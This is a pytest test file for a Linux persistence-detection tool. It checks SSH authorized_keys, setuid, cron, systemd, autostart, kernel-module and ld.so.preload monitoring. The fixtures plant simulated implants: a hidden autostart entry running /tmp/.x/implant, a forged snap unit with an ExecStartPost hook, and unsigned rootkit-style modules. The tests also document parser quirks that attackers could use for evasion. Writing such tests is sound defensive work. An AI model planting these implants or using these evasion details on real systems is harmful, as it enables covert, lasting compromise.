def test_a_line_sshd_skips_is_not_a_key(line):
    keys = dict(ed25519=typed_key("ssh-ed25519", 1), nistp256=typed_key("ecdsa-sha2-nistp256", 2),
                rsa=typed_key("ssh-rsa", 3))
    assert pw._ssh_keys(line.format(**keys).encode()) == []


@pytest.mark.parametrize("line_type, held", [
    ("ssh-rsa", "rsa-sha2-256"), ("ssh-rsa", "rsa-sha2-512"), ("rsa-sha2-512", "rsa-sha2-256"), ("ssh-rsa", "RSA"),
    ("ssh-rsa", "Rsa"), ("ssh-dss", "DSA"), ("ssh-ed25519", "ed25519"), ("sk-ssh-ed25519@openssh.com", "ED25519-SK"),
    ("sk-ecdsa-sha2-nistp256@openssh.com", "webauthn-sk-ecdsa-sha2-nistp256@openssh.com"),
])
def test_the_type_inside_a_key_is_read_by_any_of_its_names(line_type, held):
    """Inside the key, OpenSSH 9.6 reads a signature name and a short name in any case as the key's type: sshd let a
    login in with `ssh-rsa` before a key holding `rsa-sha2-256`, and with one holding `Rsa`."""
    assert [k["type"] for k in pw._ssh_keys(f"{line_type} {typed_key(held, 4)} c".encode())] == [line_type]


@pytest.mark.parametrize("line_type, held", [
    ("ecdsa-sha2-nistp256", "ECDSA"), ("sk-ecdsa-sha2-nistp256@openssh.com", "ECDSA-SK"), ("ssh-rsa", "RSA-CERT"),
    ("ssh-rsa", " RSA"), ("ssh-rsa", "rsa-sha2-256-cert-v01@openssh.com"), ("ssh-ed25519", "ssh-ed25519\0x"),
])
def test_a_type_inside_a_key_that_openssh_refuses_is_not_a_key(line_type, held):
    assert pw._ssh_keys(f"{line_type} {typed_key(held, 4)} c".encode()) == []


def test_a_commented_out_key_is_not_a_key_so_putting_it_back_is_a_key_added(tree):
    """sshd skips a line that starts with #, but its key was recorded: a key disabled that way and enabled again was
    already known, so it was not in keys_added and the change was not CRITICAL."""
    _root, home, options, manifest = tree
    put(home / ".ssh/authorized_keys", key_line(1, "me@laptop") + "# " + key_line(5, "disabled"), 0o600)
    pw.baseline(manifest, **options)
    put(home / ".ssh/authorized_keys", key_line(1, "me@laptop") + key_line(5, "disabled"), 0o600)
    changed = check(manifest, options)[("changed", "ssh", "~/.ssh/authorized_keys")]
    assert changed["severity"] == "CRITICAL" and [k["comment"] for k in changed["detail"]["keys_added"]] == ["disabled"]

def test_a_new_owner_of_a_setuid_program_is_reported(tree):
    root, _, options, manifest = tree
    (root / "usr/bin/tool").chmod(0o4755)
    pw.baseline(manifest, **options)
    real = pw._describe

    def described(path, category, *shown):
        value = real(path, category, *shown)
        if isinstance(value, dict) and path.endswith("usr/bin/tool"):
            value = dict(value, uid=value["uid"] + 1)
        return value
    pw._describe, restore = described, real
    try:
        found = check(manifest, options)
    finally:
        pw._describe = restore
    item = found[("changed", "setuid", "/usr/bin/tool")]
    assert item["severity"] == "HIGH" and item["detail"]["uid"][1] == item["detail"]["uid"][0] + 1


def test_accept_records_the_reviewed_state(tree):
    root, _, options, manifest = tree
    pw.baseline(manifest, **options)
    put(root / "etc/cron.d/reviewed", "# reviewed\n")
    assert check(manifest, options)
    assert pw.accept(manifest, **options)["action"] == "accept"
    assert pw.check(manifest, **options)["findings"] == []


def test_links_are_recorded_not_followed(tree):
    root, _, options, manifest = tree
    pw.baseline(manifest, **options)
    link = root / "etc/systemd/system/multi-user.target.wants/example.service"
    link.parent.mkdir(parents=True)
    os.symlink("/etc/systemd/system/example.service", link)
    found = check(manifest, options)
    item = found[("added", "systemd", "/etc/systemd/system/multi-user.target.wants/example.service")]
    assert item["detail"] == {"kind": "link", "target": "/etc/systemd/system/example.service"}


def test_unreadable_locations_are_reported_as_gaps(tree):
    if os.geteuid() == 0:
        pytest.skip("root reads every folder")
    root, _, options, manifest = tree
    locked = root / "etc/sudoers.d"
    locked.mkdir(parents=True)
    locked.chmod(0)
    try:
        gaps = pw.baseline(manifest, **options)["gaps"]
    finally:
        locked.chmod(0o755)
    assert {"category": "sudoers", "location": "/etc/sudoers.d/*"} in gaps


def test_a_location_with_more_entries_than_are_read_is_a_gap_not_passed_over(tree, monkeypatch):
    # Only the first MAX_MATCHES entries of one location are read, by name. An entry added after them is not seen,
    # so the check must say that location was only partly read, not report it clean.
    _, home, options, manifest = tree
    monkeypatch.setattr(pw, "MAX_MATCHES", 3)
    for name in ("a", "b", "c"):
        put(home / f".config/autostart/{name}.desktop", "[Desktop Entry]\nExec=/usr/bin/true\n")
    baseline = pw.baseline(manifest, **options)
    assert not [gap for gap in baseline["gaps"] if gap["category"] == "autostart"]
    put(home / ".config/autostart/zz-implant.desktop", "[Desktop Entry]\nExec=/tmp/.x/implant\n")
    report = pw.check(manifest, **options)
    assert not report["findings"]                                  # unseen: it sorts after the entries read
    assert [gap for gap in report["gaps"] if gap["category"] == "autostart"] == [dict(
        category="autostart", location="~/.config/autostart/*",
        reason="4 entries; only the first 3 by name were read")]


def test_the_baseline_file_must_be_private(tree):
    _, _, options, manifest = tree
    pw.baseline(manifest, **options)
    with pytest.raises(pw.PersistenceError, match="exists"):
        pw.baseline(manifest, **options)
    manifest.chmod(0o644)
    with pytest.raises(pw.PersistenceError, match="mode-600"):
        pw.check(manifest, **options)
    with pytest.raises(pw.PersistenceError, match="no persistence baseline"):
        pw.check(Path(str(manifest) + ".missing"), **options)
    os.mkfifo(str(manifest) + ".fifo", 0o600)
    with pytest.raises(pw.PersistenceError):
        pw.check(Path(str(manifest) + ".fifo"), **options)


def test_cli_exit_codes(tree, monkeypatch, capsys):
    root, _, options, manifest = tree
    real = pw.snapshot
    monkeypatch.setattr(pw, "snapshot", lambda **kw: real(**options))
    from megalodon.cli import main

    def code(*argv):
        with pytest.raises(SystemExit) as exit_:
            main(list(argv))
        return exit_.value.code
    assert code("persistence", "check", "--manifest", str(manifest)) == 2
    assert code("persistence", "baseline", "--manifest", str(manifest)) == 0
    assert code("persistence", "check", "--manifest", str(manifest)) == 0
    put(root / "etc/cron.d/new", "# new\n")
    capsys.readouterr()
    assert code("persistence", "check", "--manifest", str(manifest)) == 1
    assert json.loads(capsys.readouterr().out)["findings"][0]["category"] == "cron"


def test_a_new_kernel_module_is_high_unless_the_kernel_vouches_for_it(tree):
    """Plugging in a phone loads the kernel's own signed drivers (ipheth, cdc_ncm); a rootkit is out of tree,
    unsigned or forced, which the kernel records in the module's taint."""
    root, _, options, manifest = tree
    put(root / "proc/modules", "ext4 1 0 - Live 0x0\n")
    put(root / "sys/module/ext4/taint", "\n")
    put(root / "sys/module/module/parameters/sig_enforce", "N\n")
    pw.baseline(manifest, **options)
    lines = {"ipheth": "", "cdc_ncm": "C", "hider": "OE", "forced": "F", "gone": None}
    put(root / "proc/modules", "ext4 1 0 - Live 0x0\n" + "".join(f"{n} 1 0 - Live 0x0\n" for n in lines))
    for name, taint in lines.items():
        if taint is not None:
            put(root / f"sys/module/{name}/taint", taint + "\n")
    found = {f["location"]: f for f in pw.check(manifest, **options)["findings"] if f["category"] == "kernel_module"}
    assert {n: found[n]["severity"] for n in lines} == dict(ipheth="LOW", cdc_ncm="LOW", hider="HIGH", forced="HIGH",
                                                            gone="HIGH")
    assert found["hider"]["detail"] == dict(taint="OE", note="out of tree, unsigned")
    assert found["gone"]["detail"] == dict(taint="unreadable"), "a taint that cannot be read vouches for nothing"
    assert "signature-checked" in found["ipheth"]["detail"]["note"]
    (root / "sys/module/module/parameters/sig_enforce").unlink()
    found = {f["location"]: f for f in pw.check(manifest, **options)["findings"] if f["category"] == "kernel_module"}
    assert found["ipheth"]["severity"] == "HIGH", "without signature checks, no taint proves nothing"
    assert found["ipheth"]["detail"] == dict(taint="none", signing="this kernel does not check module signatures")


SNAP_UNIT = """[Unit]
Description=Mount unit for {name}, revision {rev}
After=snapd.mounts-pre.target
Before=snapd.mounts.target
Before=local-fs.target

[Mount]
What=/var/lib/snapd/snaps/{name}_{rev}.snap
Where=/snap/{name}/{rev}
Type=squashfs
Options=nodev,ro,x-gdu.hide,x-gvfs-hide
LazyUnmount=yes

[Install]
WantedBy=snapd.mounts.target
WantedBy=multi-user.target
"""


def snap_mount(root, name, rev, text=None, snap=True):
    unit = "snap-" + name.replace("-", "\\x2d") + f"-{rev}.mount"
    put(root / "etc/systemd/system" / unit, text or SNAP_UNIT.format(name=name, rev=rev))
    for wants in ("multi-user.target.wants", "snapd.mounts.target.wants"):
        (root / "etc/systemd/system" / wants).mkdir(parents=True, exist_ok=True)
        (root / "etc/systemd/system" / wants / unit).symlink_to(f"/etc/systemd/system/{unit}")
    if snap:
        put(root / f"var/lib/snapd/snaps/{name}_{rev}.snap", "squashfs\n")
    return "/etc/systemd/system/" + unit


def test_a_snap_refresh_s_mount_units_are_low_and_anything_else_in_their_place_is_not(tree, monkeypatch):
    """Each refresh swaps a snap's revision mount unit and its two links: 6 MEDIUM findings per snap, every time.
    Exactly what snapd writes is LOW; a unit that differs in any way stays MEDIUM."""
    root, _, options, manifest = tree
    monkeypatch.setattr(pw, "SNAP_OWNER", os.geteuid())     # root's on a real machine
    old = snap_mount(root, "beekeeper-studio", 555)
    pw.baseline(manifest, **options)
    (root / old.lstrip("/")).unlink()
    for wants in ("multi-user.target.wants", "snapd.mounts.target.wants"):
        (root / "etc/systemd/system" / wants / Path(old).name).unlink()
    new = snap_mount(root, "beekeeper-studio", 561)
    found = check(manifest, options)
    added = {k[2]: f for k, f in found.items() if k[0] == "added"}
    assert added[new]["severity"] == "LOW" and "beekeeper-studio revision 561" in added[new]["detail"]["snap"]
    assert {f["severity"] for f in added.values()} == {"LOW"} and len(added) == 3
    assert {f["severity"] for k, f in found.items() if k[0] == "removed"} == {"LOW"}
    pw.accept(manifest, **options)
    forged = {
        "runs a program": SNAP_UNIT.format(name="evil", rev=1) + "ExecStartPost=/tmp/x\n",
        "mounts another file": SNAP_UNIT.format(name="evil", rev=1).replace("snaps/evil_1", "snaps/other_1"),
        "is writable": None,
        "has no snap file": None,
        "belongs to another account": None,
    }
    for why, text in forged.items():
        unit = snap_mount(root, "evil", 1, text, snap=why != "has no snap file")
        if why == "is writable":
            (root / unit.lstrip("/")).chmod(0o666)
        if why == "belongs to another account":
            monkeypatch.setattr(pw, "SNAP_OWNER", os.geteuid() + 1)
        assert check(manifest, options)[("added", "systemd", unit)]["severity"] in ("MEDIUM", "HIGH"), why
        (root / unit.lstrip("/")).unlink()
        for wants in ("multi-user.target.wants", "snapd.mounts.target.wants"):
            (root / "etc/systemd/system" / wants / Path(unit).name).unlink()
        (root / "var/lib/snapd/snaps/evil_1.snap").unlink(missing_ok=True)


def test_enabling_another_mount_named_snap_is_not_a_snap_refresh(tree, monkeypatch):
    """A link is LOW only when its unit is a snap revision's mount itself: a recorded, unchanged snap-data.mount that
    mounts a disk is reported only through its new link, which must keep its weight."""
    root, _, options, manifest = tree
    monkeypatch.setattr(pw, "SNAP_OWNER", os.geteuid())
    put(root / "etc/systemd/system/snap-data.mount", "[Mount]\nWhat=/dev/sdb1\nWhere=/snap/data\nType=ext4\n")
    pw.baseline(manifest, **options)
    link = root / "etc/systemd/system/multi-user.target.wants/snap-data.mount"
    link.parent.mkdir(parents=True)
    link.symlink_to("/etc/systemd/system/snap-data.mount")
    found = check(manifest, options)
    assert found[("added", "systemd", "/etc/systemd/system/multi-user.target.wants/snap-data.mount")]["severity"] \
        == "MEDIUM"


@pytest.mark.parametrize("data, lines", [
    (b"/usr/lib/a.so\n", [1]),
    (b"# none here\n", []),
    (b"# " + b"x" * 30 + b"\n#libmark.so\n", [2]),        # glibc's loader reads this `#` as part of a name
    (b"# a\n# b\n", [2]),
    (b"/usr/lib/a.so\0\n/usr/lib/b.so\n", [1]),               # nothing after a NUL is read
])
def test_a_preload_library_sign_is_where_glibc_finds_a_library(tmp_path, data, lines):
    path = tmp_path / "ld.so.preload"
    path.write_bytes(data)
    entry = pw._describe(str(path), "preload")
    assert [s["line"] for s in entry.get("signs", [])] == lines
    assert all(s["sign"] == "preload_library" for s in entry.get("signs", []))
